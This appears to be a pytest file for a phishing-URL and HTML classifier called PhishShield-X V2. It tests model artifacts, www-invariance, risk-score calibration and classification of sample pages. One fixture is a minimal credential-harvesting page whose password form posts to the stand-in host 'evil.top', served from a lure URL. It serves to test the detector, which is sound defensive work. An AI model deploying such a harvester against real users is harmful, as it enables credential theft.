"""Unit and integration tests for PhishShield-X Model V2 and de-biased features."""

from __future__ import annotations

import json
import math

from src.config import MODEL_PATH, MODEL_V2_PATH, V2_REPORT_PATH
from src.feature_extractor import extract_url_features, parse_html_features
from src.features_v2 import (
    apply_v2_transforms_to_live_features,
    extract_v2_url_features,
    registrable_domain_from_url,
)
from src.model_loader import load_model_bundle, predict_from_features
from src.risk_assessment import compute_calibrated_risk_score


def test_v2_artifact_and_v1_preserved():
    assert MODEL_PATH.is_file()
    assert MODEL_V2_PATH.is_file()
    assert V2_REPORT_PATH.is_file()

    b1 = load_model_bundle(MODEL_PATH)
    b2 = load_model_bundle(MODEL_V2_PATH)
    assert b1.version == "v1"
    assert len(b1.features) == 60
    assert b2.version == "v2"
    assert b2.variant_name == "v2_core_aug"
    assert len(b2.features) == 56
    assert "LineOfCode" not in b2.features
    assert "LargestLineLength" not in b2.features
    assert "PathLength" not in b2.features
    assert "PathDepth" not in b2.features
    assert 0.05 <= b2.threshold <= 0.95


def test_www_canonical_invariance():
    f_bare = extract_v2_url_features("https://github.com")
    f_www = extract_v2_url_features("https://www.github.com")
    assert f_bare == f_www
    assert f_bare["NoOfSubDomain"] == 0
    assert f_bare["HasSensitiveWord"] == 0
    assert registrable_domain_from_url("https://sub.bbc.co.uk/news") == "bbc.co.uk"


def test_v2_linear_risk_score_calibration():
    thr = 0.30
    assert compute_calibrated_risk_score(0.00013, thr) < 1.0
    assert compute_calibrated_risk_score(0.15, thr) < 30.0
    assert compute_calibrated_risk_score(0.299, thr) < 50.0
    assert compute_calibrated_risk_score(thr, thr) == 50.0
    assert compute_calibrated_risk_score(0.87, thr) >= 85.0
    assert compute_calibrated_risk_score(1.0, thr) == 100.0


def test_v2_predicts_phish_and_legit_consistently():
    b2 = load_model_bundle(MODEL_V2_PATH)

    # Legit minimal homepage (mirrors modern root site without requiring www. or LineOfCode)
    legit_html = """<!doctype html><html><head>
      <title>Acme Labs</title>
      <meta name="description" content="Acme Labs official portal">
      <meta name="viewport" content="width=device-width, initial-scale=1">
      <link rel="icon" href="/favicon.ico">
    </head><body>""" + "".join(f"<a href='/p{i}'>Page {i}</a>" for i in range(40)) + (
        "<img src='/a.png'><img src='/b.png'><link rel='stylesheet' href='/s.css'>"
        "<script src='/a.js'></script><footer>© 2026 Acme Labs</footer></body></html>"
    )
    legit_url = "https://acmelabs.example"
    uf = extract_url_features(legit_url)
    hf, _ = parse_html_features(legit_html, legit_url, is_https=1, robots_flag=1, has_url_redirect=0, has_self_redirect=0)
    raw = {**uf, **hf}
    v2_legit = apply_v2_transforms_to_live_features(legit_url, raw, b2.features)
    p_l, _, cls_l, _ = predict_from_features(v2_legit, b2)
    assert cls_l == 0
    assert p_l < b2.threshold

    # Bare vs www. MUST give identical probability
    v2_legit_www = apply_v2_transforms_to_live_features("https://www.acmelabs.example", raw, b2.features)
    p_l_www, _, cls_l_www, _ = predict_from_features(v2_legit_www, b2)
    assert cls_l_www == 0
    assert math.isclose(p_l, p_l_www, abs_tol=1e-12)

    # Phishing credential harvester with external form submit
    phish_url = "http://secure-verify-account.xyz/login"
    phish_html = "<html><head><title>Verify</title></head><body><form action='http://evil.top/s'><input type='password'><input type='submit' value='Login'></form><a href='#'>Help</a></body></html>"
    uf_p = extract_url_features(phish_url)
    hf_p, _ = parse_html_features(phish_html, phish_url, is_https=0, robots_flag=0, has_url_redirect=0, has_self_redirect=0)
    v2_phish = apply_v2_transforms_to_live_features(phish_url, {**uf_p, **hf_p}, b2.features)
    p_p, _, cls_p, _ = predict_from_features(v2_phish, b2)
    assert cls_p == 1
    assert p_p >= b2.threshold


def test_v2_evaluation_report_integrity():
    report = json.loads(V2_REPORT_PATH.read_text(encoding="utf-8"))
    w = report["winner"]
    ds = report["dataset_summary"]
    assert ds["excluded_benchmark_rows"] > 0
    assert report["v2_candidates"][w]["test_metrics"]["f1"] >= 0.99
    assert report["v2_candidates"][w]["external_eval"]["live_legit_fpr"] == 0.0
    assert report["v2_candidates"][w]["external_eval"]["phish_recall"] == 1.0
